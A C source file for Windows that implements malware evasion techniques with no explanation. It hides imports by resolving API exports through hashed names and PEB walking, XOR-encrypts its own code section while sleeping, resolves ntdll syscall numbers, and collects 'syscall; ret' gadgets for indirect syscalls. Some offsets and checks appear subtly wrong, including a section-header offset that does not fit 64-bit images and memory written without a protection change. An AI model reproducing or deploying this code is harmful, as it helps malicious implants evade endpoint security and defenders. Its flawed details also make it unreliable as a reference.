#include <windows.h>
#include <stdlib.h>
#include <string.h>
#include <intrin.h>


static unsigned long _hash_string(const char* str) {
    unsigned long h = 5381;
    int c;
    while ((c = *str++)) h = ((h << 5) + h) + c;
    return h;
}

static void* _resolve_export(void* module, unsigned long hash_target) {
    if (!module) return 0;

    unsigned char* base = (unsigned char*)module;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    if (nt_offset > 1024) return 0;

    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));
        if (_hash_string((const char*)name_addr) == hash_target) {
            unsigned short ord = ords_ptr[i];
            return (void*)(base + *(unsigned int*)(funcs_ptr + (ord * 4)));
        }
    }

    return 0;
}


static unsigned long _get_image_base(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;
    return *(unsigned long*)((unsigned char*)peb + 0x10);
}

static unsigned char* _find_text_section(unsigned long base) {
    unsigned char* dos_hdr = (unsigned char*)base;
    unsigned int e_lfanew = *(unsigned int*)(dos_hdr + 0x3C);
    if (e_lfanew > 1024) return 0;

    unsigned char* nt_hdr = dos_hdr + e_lfanew;
    unsigned short num_sections = *(unsigned short*)(nt_hdr + 6);

    unsigned char* sec_hdr = nt_hdr + 24 + 96;

    for (unsigned short i = 0; i < num_sections; i++) {
        unsigned char* current_sec = sec_hdr + (i * 40);
        char sec_name[9];
        for (int j = 0; j < 8; j++) sec_name[j] = current_sec[j];
        sec_name[8] = 0;

        if (sec_name[0] == '.' && sec_name[1] == 't' && sec_name[2] == 'e' && sec_name[3] == 'x' && sec_name[4] == 't') {
            unsigned long va = *(unsigned int*)(current_sec + 12);
            unsigned long size = *(unsigned int*)(current_sec + 8);
            return (unsigned char*)(base + va);
        }
    }

    return 0;
}

static unsigned long _get_text_size(unsigned long base) {
    unsigned char* dos_hdr = (unsigned char*)base;
    unsigned int e_lfanew = *(unsigned int*)(dos_hdr + 0x3C);
    if (e_lfanew > 1024) return 0;

    unsigned char* nt_hdr = dos_hdr + e_lfanew;
    unsigned short num_sections = *(unsigned short*)(nt_hdr + 6);

    unsigned char* sec_hdr = nt_hdr + 24 + 96;

    for (unsigned short i = 0; i < num_sections; i++) {
        unsigned char* current_sec = sec_hdr + (i * 40);
        if (current_sec[0] == '.' && current_sec[1] == 't' && current_sec[2] == 'e' && current_sec[3] == 'x' && current_sec[4] == 't') {
            return *(unsigned int*)(current_sec + 8);
        }
    }

    return 0;
}

static void _xor_buffer(unsigned char* buffer, unsigned long size, unsigned long key) {
    for (unsigned long i = 0; i < size; i++) {
        buffer[i] ^= (unsigned char)((key >> (i % 4)) & 0xFF);
    }
}

static unsigned long _random_key(void) {
    unsigned long key = 0;
    __asm__ (
        "rdtsc\n\t"
        "movl %%eax, %0\n\t"
        : "=r" (key)
    );
    return key;
}


void _sleep_encrypted(unsigned long ms) {
    unsigned long base = _get_image_base();
    if (!base) return;

    unsigned char* text_ptr = _find_text_section(base);
    if (!text_ptr) return;

    unsigned long text_size = _get_text_size(base);
    if (!text_size) return;

    unsigned long xor_key = _random_key();

    _xor_buffer(text_ptr, text_size, xor_key);

    Sleep(ms);

    _xor_buffer(text_ptr, text_size, xor_key);
}


int _resolve_ssn(void* ntdll, const char* func_name, unsigned short* ssn) {
    if (!ntdll || !func_name || !ssn) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));

        int match = 1;
        unsigned int j = 0;
        while (func_name[j] && name_addr[j]) {
            if (func_name[j] != name_addr[j]) {
                match = 0;
                break;
            }
            j++;
        }

        if (!match || func_name[j] != 0 || name_addr[j] != 0) continue;

        unsigned short ord = ords_ptr[i];
        unsigned char* func_addr = base + *(unsigned int*)(funcs_ptr + (ord * 4));

        unsigned char opcode_1 = func_addr[0];
        unsigned char opcode_2 = func_addr[1];

        if (opcode_1 == 0x4C && opcode_2 == 0x8B) {
            unsigned char ssn_byte = func_addr[4];
            unsigned char check_byte = func_addr[5];

            if (check_byte == 0xC3 || (check_byte == 0x90 && func_addr[6] == 0xC3)) {
                *ssn = (unsigned short)ssn_byte;
                return 1;
            }
        }
    }

    return 0;
}


void** _build_gadget_pool(void* ntdll, unsigned int* count) {
    if (!ntdll || !count) return 0;

    void** pool = (void**)malloc(256 * sizeof(void*));
    if (!pool) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned char* text_start = base + 0x1000;
    unsigned char* text_end = base + 0x100000;
    unsigned int found = 0;

    for (unsigned char* ptr = text_start; ptr < text_end - 2; ptr++) {
        if (ptr[0] == 0x0F && ptr[1] == 0x05 && ptr[2] == 0xC3) {
            if (found < 256) {
                pool[found] = (void*)ptr;
                found++;
            }
        }
    }

    *count = found;
    return pool;
}
